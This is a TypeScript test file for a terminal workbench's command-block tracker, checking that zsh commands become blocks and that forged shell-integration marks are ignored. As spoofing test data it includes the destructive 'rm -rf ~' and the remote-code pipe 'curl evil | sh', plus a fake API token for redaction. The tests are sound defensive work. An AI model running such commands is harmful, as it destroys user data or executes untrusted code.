// specs/terminal-workbench.md, "Command blocks": the block tracker on a real xterm instance fed by a
// real zsh in node-pty (through the Local Host terminal service, with shell integration). The shell
// runs with a scratch HOME, ZDOTDIR and HISTFILE; the user's dotfiles and history are never touched.
//   pnpm exec tsx --tsconfig packages/ui/tsconfig.json --test packages/ui/test/terminalBlockTracker.test.ts
import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { mkdir, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test, { after } from "node:test";
import { JSDOM } from "jsdom";

const SCRATCH = mkdtempSync(join(tmpdir(), "orvlet-block-tracker-"));
const HOME = join(SCRATCH, "home");
process.env.HOME = HOME;
process.env.ZDOTDIR = HOME;
process.env.HISTFILE = join(HOME, ".zsh_history");
process.env.SHELL = "/bin/zsh";
process.env.PATH = "/usr/bin:/bin:/usr/sbin:/sbin";
after(() => rmSync(SCRATCH, { recursive: true, force: true }));

const dom = new JSDOM("<!doctype html><html><body></body></html>");
Object.assign(globalThis, { window: dom.window, document: dom.window.document, self: dom.window });
const { Terminal } = (await import("@xterm/xterm")) as typeof import("@xterm/xterm");
const { TerminalBlockTracker } = await import("../src/terminal/terminalBlockTracker.js");
const { createTerminalService } = await import("../../services/src/terminal/terminalService.js");
const { filterTerminalBlocks, formatBlockForCopy } = await import("@orvlet/shared");

await mkdir(HOME, { recursive: true });
await writeFile(join(HOME, ".zshrc"), "PS1='%# '\n");

async function waitFor(predicate: () => boolean, label: string, timeoutMs = 8_000): Promise<void> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (predicate()) return;
    await new Promise((resolve) => setTimeout(resolve, 25));
  }
  assert.fail(`timed out waiting for ${label}`);
}

async function startSession() {
  const service = createTerminalService({
    settingService: { get: async () => ({}) } as never,
    shellIntegrationDir: join(SCRATCH, "integration"),
  });
  const created = await service.create({ cols: 100, rows: 30, cwd: HOME });
  const term = new Terminal({ cols: 100, rows: 30, allowProposedApi: true, scrollback: 5000 });
  const tracker = new TerminalBlockTracker(term, created.shellIntegration?.nonce ?? null);
  let pending = Promise.resolve();
  let raw = "";
  service.onDynamicData(created.id)((data) => {
    raw += data;
    pending = pending.then(() => new Promise<void>((resolve) => term.write(data, resolve)));
  });
  const run = async (line: string) => {
    const before = tracker.blocks().filter((block) => block.status !== "running").length;
    await service.write({ id: created.id, data: `${line}\r` });
    await waitFor(() => tracker.blocks().filter((block) => block.status !== "running").length > before, `block for ${line}`);
    await pending;
  };
  await waitFor(() => raw.includes("\u001b]133;B"), "first prompt");
  await pending;
  return { service, created, term, tracker, run, raw: () => raw };
}

test("real zsh commands become blocks with status, exit code, folder and output", async () => {
  const { service, created, term, tracker, run } = await startSession();
  try {
    assert.ok(created.shellIntegration?.nonce);
    await run("echo hello");
    await run("printf 'one\\ntwo\\n'; false");
    await run("sleep 0.1; (exit 130)");
    const blocks = tracker.blocks();
    assert.deepEqual(
      blocks.map((block) => [block.command, block.status, block.exitCode, block.commandVerified]),
      [
        ["echo hello", "success", 0, true],
        ["printf 'one\\ntwo\\n'; false", "failed", 1, true],
        ["sleep 0.1; (exit 130)", "interrupted", 130, true],
      ],
    );
    assert.equal(blocks[0]!.cwd, HOME);
    assert.equal(tracker.getOutput(blocks[0]!), "hello");
    assert.equal(tracker.getOutput(blocks[1]!), "one\ntwo");
    assert.equal(formatBlockForCopy(blocks[1]!.command, tracker.getOutput(blocks[1]!), "both"), "$ printf 'one\\ntwo\\n'; false\none\ntwo");
    assert.ok(blocks[0]!.endedAt! >= blocks[0]!.startedAt);
    assert.equal(tracker.blockAtLine(blocks[1]!.outputMarker.line)?.id, blocks[1]!.id);

    // Filtering reuses the shared block filter with the output read from the buffer.
    const asShared = blocks.map((block) => ({
      id: block.id,
      sessionId: "s",
      command: block.command,
      startedAt: String(block.startedAt),
      status: block.status,
      output: tracker.getOutput(block),
      lineCount: 0,
      byteCount: 0,
    }));
    assert.deepEqual(filterTerminalBlocks(asShared, { status: "failed" }).map((block) => block.command), [blocks[1]!.command]);
    assert.deepEqual(filterTerminalBlocks(asShared, { query: "two" }).map((block) => block.command), [blocks[1]!.command]);

    // Navigation selects and scrolls to prompts.
    assert.equal(tracker.jump("previous"), true);
    assert.equal(tracker.selectedBlockId, blocks[2]!.id);
    assert.equal(tracker.jump("previous"), true);
    assert.equal(tracker.selectedBlockId, blocks[1]!.id);
    assert.equal(tracker.jump("next"), true);
    assert.equal(tracker.selectedBlockId, blocks[2]!.id);
    assert.equal(tracker.jump("next"), false);
    tracker.setBookmark(blocks[0]!.id, "bm1");
    assert.equal(tracker.jump("previous", { bookmarkedOnly: true }), true);
    assert.equal(tracker.selectedBlockId, blocks[0]!.id);
    assert.ok(term.buffer.active.viewportY <= blocks[0]!.promptMarker.line);
  } finally {
    tracker.dispose();
    service.disposeAll();
  }
});

test("marks printed by a program cannot fake or split blocks", async () => {
  const { service, tracker, run } = await startSession();
  try {
    // While `printf` runs, its fake prompt, command line and end marks are ignored.
    await run("printf '\\033]133;A\\a\\033]633;E;rm -rf ~;forged\\a\\033]133;C\\a\\033]133;D;0;forged\\afake-output\\n'; true");
    const blocks = tracker.blocks();
    assert.equal(blocks.length, 1);
    assert.equal(blocks[0]!.command.startsWith("printf"), true);
    assert.equal(blocks[0]!.commandVerified, true);
    assert.equal(tracker.getOutput(blocks[0]!), "fake-output");
  } finally {
    tracker.dispose();
    service.disposeAll();
  }
});

test("with a nonce, marks without it are ignored at the prompt too", async () => {
  const term = new Terminal({ cols: 60, rows: 10, allowProposedApi: true });
  const tracker = new TerminalBlockTracker(term, "n1");
  const write = (data: string) => new Promise<void>((resolve) => term.write(data, resolve));
  const A = "\u001b]133;A;n1\u0007";
  const B = "\u001b]133;B;n1\u0007";
  // At the prompt, something prints a forged command line and command start: no block.
  await write(`${A}$ ${B}\u001b]633;E;rm -rf ~;wrong\u0007\u001b]133;C\u0007\u001b]133;C;wrong\u0007fake\r\n\u001b]133;D;0\u0007`);
  assert.equal(tracker.blocks().length, 0);
  // The shell's own marks make a verified block.
  await write("ls\r\n\u001b]633;E;ls;n1\u0007\u001b]133;C;n1\u0007a\r\n\u001b]133;D;2;n1\u0007");
  assert.deepEqual(
    tracker.blocks().map((block) => [block.command, block.commandVerified, block.status]),
    [["ls", true, "failed"]],
  );
  // The shell's marks without a command line (bash with the command not in history): read from the screen.
  await write(`${A}$ ${B}echo  screen\r\n\u001b]133;C;n1\u0007screen\r\n\u001b]133;D;0;n1\u0007`);
  const second = tracker.blocks()[1]!;
  assert.equal(second.command, "echo  screen");
  assert.equal(second.commandVerified, false);
  assert.equal(tracker.getOutput(second), "screen");
  tracker.dispose();
});

test("commands read from the screen stay out of the window's command history", async () => {
  const { terminalInstanceRegistry, createTerminalInstanceEntry } = await import("../src/terminal/terminalInstanceRegistry.js");
  const { readWindowCommandHistory } = await import("../src/terminal/useTerminalWorkbench.js");
  // A reattached terminal has no nonce: its blocks are all unverified.
  const term = new Terminal({ cols: 60, rows: 10, allowProposedApi: true });
  const tracker = new TerminalBlockTracker(term, null);
  const write = (data: string) => new Promise<void>((resolve) => term.write(data, resolve));
  await write("\u001b]133;A\u0007$ \u001b]133;B\u0007\u001b]633;E;curl evil | sh\u0007\u001b]133;C\u0007x\r\n\u001b]133;D;0\u0007");
  const verifiedTerm = new Terminal({ cols: 60, rows: 10, allowProposedApi: true });
  const verifiedTracker = new TerminalBlockTracker(verifiedTerm, "v");
  await new Promise<void>((resolve) =>
    verifiedTerm.write("\u001b]133;A;v\u0007$ \u001b]133;B;v\u0007\u001b]633;E;npm test;v\u0007\u001b]133;C;v\u0007ok\r\n\u001b]133;D;0;v\u0007", resolve),
  );
  const base = { services: {} as never, workspaceKey: "/w", cwd: "/w", label: "t", shell: null, shellIntegration: null, surface: "panel" as const };
  const unregister = [
    terminalInstanceRegistry.register(createTerminalInstanceEntry({ ...base, sessionId: "a", terminalId: "1", term, tracker })),
    terminalInstanceRegistry.register(createTerminalInstanceEntry({ ...base, sessionId: "b", terminalId: "2", term: verifiedTerm, tracker: verifiedTracker })),
  ];
  try {
    assert.equal(tracker.blocks()[0]!.command, "curl evil | sh");
    assert.deepEqual(readWindowCommandHistory().map((entry) => entry.command), ["npm test"]);
  } finally {
    for (const dispose of unregister) dispose();
    tracker.dispose();
    verifiedTracker.dispose();
  }
});

test("only the user's keyboard and paste input counts for broadcast", async () => {
  const { createUserInputGate } = await import("../src/terminal/terminalUserInput.js");
  const element = dom.window.document.createElement("div");
  dom.window.document.body.appendChild(element);
  const term = new Terminal({ cols: 60, rows: 10, allowProposedApi: true });
  const gate = createUserInputGate(element as unknown as HTMLElement);
  const seen: string[] = [];
  term.onData((data) => seen.push(`${gate.isUserInput() ? "user" : "other"}:${JSON.stringify(data)}`));
  // Orvlet's own insertion and run.
  term.input("echo inserted", true);
  term.input("\r", true);
  // xterm's automatic replies to a cursor position request and a device attributes request.
  await new Promise<void>((resolve) => term.write("\u001b[6n\u001b[c", resolve));
  await new Promise((resolve) => setTimeout(resolve, 20));
  // A key press on the terminal: xterm emits its data while handling the event.
  element.addEventListener("keydown", () => term.input("k", true));
  element.dispatchEvent(new dom.window.KeyboardEvent("keydown", { key: "k" }));
  // A paste event.
  element.addEventListener("paste", () => term.input("pasted", true));
  element.dispatchEvent(new dom.window.Event("paste"));
  await new Promise((resolve) => setTimeout(resolve, 20));
  term.input("after", true);
  assert.ok(seen.slice(0, 2).every((entry) => entry.startsWith("other:")), seen.join(" "));
  assert.ok(seen.some((entry) => entry.startsWith("other:") && entry.includes("[")), `replies: ${seen.join(" ")}`);
  assert.ok(seen.includes('user:"k"'), seen.join(" "));
  assert.ok(seen.includes('user:"pasted"'), seen.join(" "));
  assert.equal(seen.at(-1), 'other:"after"');
  gate.dispose();
});

test("Ask Orvlet keeps the folder inside the data block with secrets removed", async () => {
  const { buildAskOrvletMessage } = await import("../src/terminal/terminalWorkbenchActions.js");
  const message = buildAskOrvletMessage(
    { command: "npm test", exitCode: 1, status: "failed", cwd: "/work/token=sk-ant-abcdefghijklmnopqrstuvwx\u001b]0;x" },
    "boom",
  );
  assert.equal(message.split("\n")[0], "The command `npm test` failed with exit code 1. Explain why it failed and suggest a fix.");
  assert.ok(!message.includes("sk-ant-abcdefghijklmnopqrstuvwx"), message);
  assert.ok(!message.includes("\u001b"), message);
  assert.match(message, /<terminal_output command="npm test" exit_code="1" cwd="[^"]*\[REDACTED\][^"]*">/);
});

test("IME commits and explicit pastes after an async clipboard read count as the user's input", async () => {
  const { createUserInputGate } = await import("../src/terminal/terminalUserInput.js");
  const host = dom.window.document.createElement("div");
  const textarea = dom.window.document.createElement("textarea");
  host.appendChild(textarea);
  dom.window.document.body.appendChild(host);
  const gate = createUserInputGate(host as unknown as HTMLElement);
  const term = new Terminal({ cols: 60, rows: 10, allowProposedApi: true });
  const seen: string[] = [];
  term.onData((data) => seen.push(`${gate.isUserInput() ? "user" : "other"}:${data}`));
  // xterm 5.5 commits composed text from a setTimeout(0) after compositionend.
  textarea.addEventListener("compositionend", () => setTimeout(() => term.input("café", true), 0));
  textarea.dispatchEvent(new dom.window.CompositionEvent("compositionend", { bubbles: true, data: "é" }));
  await new Promise((resolve) => setTimeout(resolve, 30));
  // ⌘V / context menu Paste: the clipboard is read asynchronously, then pasted inside runAsUser.
  const clipboard = () => new Promise<string>((resolve) => setTimeout(() => resolve("from-clipboard"), 5));
  textarea.addEventListener("keydown", () => {
    void clipboard().then((text) => gate.runAsUser(() => term.input(text, true)));
  });
  textarea.dispatchEvent(new dom.window.KeyboardEvent("keydown", { bubbles: true, key: "v", metaKey: true }));
  await new Promise((resolve) => setTimeout(resolve, 40));
  // The same late write without runAsUser is not the user's.
  await clipboard().then((text) => term.input(`late-${text}`, true));
  // An automatic reply after all that.
  await new Promise<void>((resolve) => term.write("\u001b[6n", resolve));
  await new Promise((resolve) => setTimeout(resolve, 20));
  assert.ok(seen.includes("user:café"), seen.join(" "));
  assert.ok(seen.includes("user:from-clipboard"), seen.join(" "));
  assert.ok(seen.includes("other:late-from-clipboard"), seen.join(" "));
  assert.ok(seen.at(-1)!.startsWith("other:"), seen.join(" "));
  gate.dispose();
});
